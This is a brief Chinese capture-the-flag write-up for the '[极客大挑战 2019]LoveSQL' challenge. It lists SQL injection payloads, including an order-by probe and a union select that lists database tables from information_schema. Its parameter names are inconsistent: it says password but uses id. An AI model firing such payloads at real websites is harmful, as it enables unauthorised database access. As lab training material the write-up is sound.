**[极客大挑战 2019]LoveSQL**



这道题它的注入点不在 username ,而是在 password 里面，我们是由

?username=admin' and 1=1-- -&password=123456   得出密码中 '   ' 的特性的。



因此在密码的后面进行 SQL 注入：

?id=1' order by 1--+
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+




